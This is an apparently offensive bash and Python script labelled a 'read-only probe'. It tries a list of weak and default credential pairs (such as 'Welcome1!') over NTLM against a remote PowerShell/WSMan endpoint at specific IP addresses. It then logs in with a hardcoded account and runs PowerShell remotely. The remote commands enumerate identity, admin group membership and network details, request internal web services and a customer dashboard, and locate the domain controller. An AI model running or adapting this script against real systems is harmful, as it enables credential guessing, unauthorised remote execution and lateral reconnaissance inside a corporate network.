#!/bin/bash
# read-only probe: .52:444/powershell gates + pypsrp WSMan session + on-box curls
set +e
echo "### $(date -u +%FT%TZ)  runner=$(hostname)"
echo "EGRESS=$(curl -s -m 10 https://api.ipify.org)"
echo "CTL139=$(curl -s -k -m 15 -o /dev/null -w '%{http_code}/%{size_download}' https://169.50.226.139/)"
echo "CTL146_443=$(curl -s -k -m 15 -o /dev/null -w '%{http_code}' https://169.50.226.146/)"
for cred in "ANON:" "CORP\\zzq-7f9k2x:bad" "CORP\\it:Welcome1!" "CORP\\support:Welcome1!"; do
  tag="${cred%%:*}"; rest="${cred#*:}"
  if [ "$tag" = "ANON" ]; then auth=""; else auth="--ntlm -u ${tag}\\${rest%%:*}"; fi
  [ "$tag" = "ANON" ] && auth=""
  if [ "$tag" != "ANON" ]; then auth="--ntlm -u ${tag}:${rest}"; fi
  code=$(curl -s -k --http1.1 -m 25 -o /tmp/b_$RANDOM.txt -D /tmp/h.txt -w '%{http_code}/%{size_download}' $auth -X POST -H 'Content-Type: application/soap+xml;charset=UTF-8' --data '' https://149.7.32.52:444/powershell/)
  echo "GATE[${tag}] = ${code}  $(grep -i -m1 '^www-authenticate' /tmp/h.txt | tr -d '\r' | cut -c1-60)"
done
python3 -m pip install --quiet --disable-pip-version-check requests_ntlm pypsrp 2>&1 | tail -1
python3 - <<'PY'
import traceback
PS = r"""
'HOSTNAME=' + (hostname)
'WHOAMI=' + (whoami)
'GROUPS=' + ((whoami /groups | Select-String -Pattern 'Domain Admins|Administrators|Remote Management') -join ';')
'LOGONSERVER=' + $env:LOGONSERVER
'OSVER=' + (Get-CimInstance Win32_OperatingSystem).Version
'IPV4=' + ((ipconfig | Select-String 'IPv4') -join ';')
foreach ($u in @('http://localhost:8005/','http://localhost:8005/?wsdl','http://10.165.64.213:8005/','http://10.165.64.213:8005/?wsdl','http://169.50.226.146:8005/','https://169.50.226.146/','https://169.50.226.145/CustomerDashboard/Index?custId=339335')) {
  try {
    $h = @{}
    if ($u -like '*169.50.226.145*') { $h['Host']='customermanagement.boats.corp.local' }
    $r = Invoke-WebRequest -UseBasicParsing -SkipCertificateCheck -TimeoutSec 10 -Headers $h $u
    $c = [string]$r.Content
    'BOX ' + $u + ' => ' + [int]$r.StatusCode + ' len=' + $c.Length + ' body=' + (($c.Substring(0,[Math]::Min(220,$c.Length))) -replace '\s+',' ')
  } catch {
    'BOX ' + $u + ' ERR=' + $_.Exception.Message
  }
}
try { 'NLTEST=' + ((nltest /dsgetdc:corp.local | Select-String 'DC:') -join ';') } catch { 'NLTEST ERR=' + $_.Exception.Message }
"""
try:
    from pypsrp.client import Client
    c = Client('149.7.32.52', username='CORP\\it', password='Welcome1!', ssl=True, port=444, path='powershell',
               auth='negotiate', encryption='auto', cert_validation=False,
               operation_timeout=120, read_timeout=120, connection_timeout=30)
    try:
        print('IDENTIFY=', str(c.wsman.identify())[:400])
    except Exception as ie:
        print('IDENTIFY_ERR=', str(ie)[:300])
    o, e, rc = c.execute_ps(PS)
    print('=== STDOUT ==='); print(o)
    print('=== STDERR ==='); print(e)
    print('=== RC ===', rc)
except Exception as ex:
    print('PYPSRP_FAIL', type(ex).__name__, str(ex)[:600])
    traceback.print_exc()
PY
echo "### END"
